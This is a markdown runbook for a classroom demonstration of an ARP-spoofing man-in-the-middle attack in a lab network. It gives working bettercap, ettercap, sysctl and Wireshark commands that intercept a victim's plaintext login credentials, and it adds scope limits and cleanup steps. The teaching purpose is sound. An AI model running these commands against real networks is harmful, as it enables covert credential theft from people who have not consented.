# MITM attack runbook

Run on the **attacker** machine (Client2) against the **victim** (Client1)
and **server**. Read `ethics-banner.md` to the jury before starting. Have
`fallback-plan.md` open in case live networking misbehaves mid-demo.

## 0. Gather the three facts

```bash
# on the server
ip a show enp0s8        # SERVER_IP, e.g. 192.168.100.10

# on the victim (Client1)
ip a show enp0s8        # VICTIM_IP, e.g. 192.168.100.101

# on the attacker (Client2)
ip a show enp0s8        # confirms ATTACKER_IFACE, e.g. enp0s8
```

Export them for convenience on the attacker machine:

```bash
export SERVER_IP=192.168.100.10
export VICTIM_IP=192.168.100.101
export IFACE=enp0s8
```

## 1. Install tooling (once, needs internet — do this well before the demo)

```bash
sudo apt update
sudo apt install -y bettercap wireshark ettercap-text-only
```

If prompted during Wireshark's install about non-root packet capture,
choose "yes" so you don't need `sudo` for the GUI.

## 2. Enable IP forwarding — this is what keeps the victim alive

Without this, ARP spoofing just breaks the victim's connection (a DoS, not
an interception). This one line is the difference:

```bash
sudo sysctl -w net.ipv4.ip_forward=1
```

Verify: `cat /proc/sys/net/ipv4/ip_forward` → `1`.

## 3. Start Wireshark, filtered to just the server traffic

```bash
sudo wireshark -i $IFACE -f "host $SERVER_IP" &
```

Inside Wireshark's display filter bar, narrow further to HTTP once capture
is running:

```
http and ip.addr == 192.168.100.10
```

## 4. Start the ARP spoof with bettercap (primary tool)

```bash
sudo bettercap -iface $IFACE
```

Inside the bettercap prompt:

```
set arp.spoof.targets 192.168.100.101
set arp.spoof.fullduplex true
arp.spoof on
net.sniff on
```

- `arp.spoof.targets` = the victim only (don't spoof the whole subnet in a
  classroom demo — keep the blast radius to the one machine you're
  demonstrating against).
- `fullduplex true` spoofs both directions (victim→server *and*
  server→victim), so you see the full conversation, not just one leg.
- `net.sniff on` prints sniffed credentials directly in the bettercap
  console as a bonus — useful as a second, independent confirmation next to
  Wireshark.

## 5. From the victim, trigger the real login

```bash
# on Client1 (victim)
curl -s -X POST --data '{"username":"official","password":"rally2026"}' \
  http://192.168.100.10:8080/login
```

Show the victim still gets a normal `{"token": "...", "role": "admin"}`
response — *this is the point*: interception is invisible to the victim.

## 6. Reveal the capture in Wireshark

1. Find the `POST /login` packet in the filtered capture list.
2. Right-click → **Follow → HTTP Stream**.
3. The request body is plaintext:
   ```
   {"username":"official","password":"rally2026"}
   ```
4. (Optional, dramatic) point out the same credentials also printed live in
   the bettercap console from `net.sniff on`.

## 7. Feed the dashboard's MITM Theatre (optional but recommended)

If you're running the themed dashboard (`dashboard/`), export the capture so
`mitm/capture_bridge.py` can pick it up and light up the "CREDENTIALS
INTERCEPTED" panel from the *real* event:

```bash
# bettercap: log sniffed events to a file bettercap_bridge.py can tail
sudo bettercap -iface $IFACE -eval "set events.stream.output /tmp/bettercap_events.log; events.stream on"
```

then, in another terminal on the same machine:

```bash
python3 mitm/capture_bridge.py --source /tmp/bettercap_events.log \
  --dashboard http://<dashboard-host>:9090/api/mitm-events
```

See `mitm/README.md` for exactly what `capture_bridge.py` looks for and
what it refuses to do.

## 8. Cleanup — do this every time, even if the demo is over

```
arp.spoof off
net.sniff off
```
exit bettercap, then:
```bash
sudo sysctl -w net.ipv4.ip_forward=0
```

Confirm the victim's ARP table recovers the server's real MAC within a few
seconds (`ip neigh` on the victim).

---

## Fallback: ettercap (if bettercap misbehaves)

```bash
sudo ettercap -T -i $IFACE -M arp:remote /$SERVER_IP// /$VICTIM_IP//
```

- `-T` = text UI, `-M arp:remote` = ARP MITM with remote (internet-bound)
  traffic also relayed, `/ip//` = target by IP with no port restriction.
- Ettercap enables IP forwarding itself when the MITM module starts — you
  can skip step 2, but it's worth leaving the explicit `sysctl` run anyway
  so you can *show* and explain that specific setting to the jury.
- Captured credentials for HTTP auth / known plaintext forms print directly
  in ettercap's own output; otherwise follow the same Wireshark steps above.
- Stop with `q` inside ettercap; it restores ARP tables on exit.
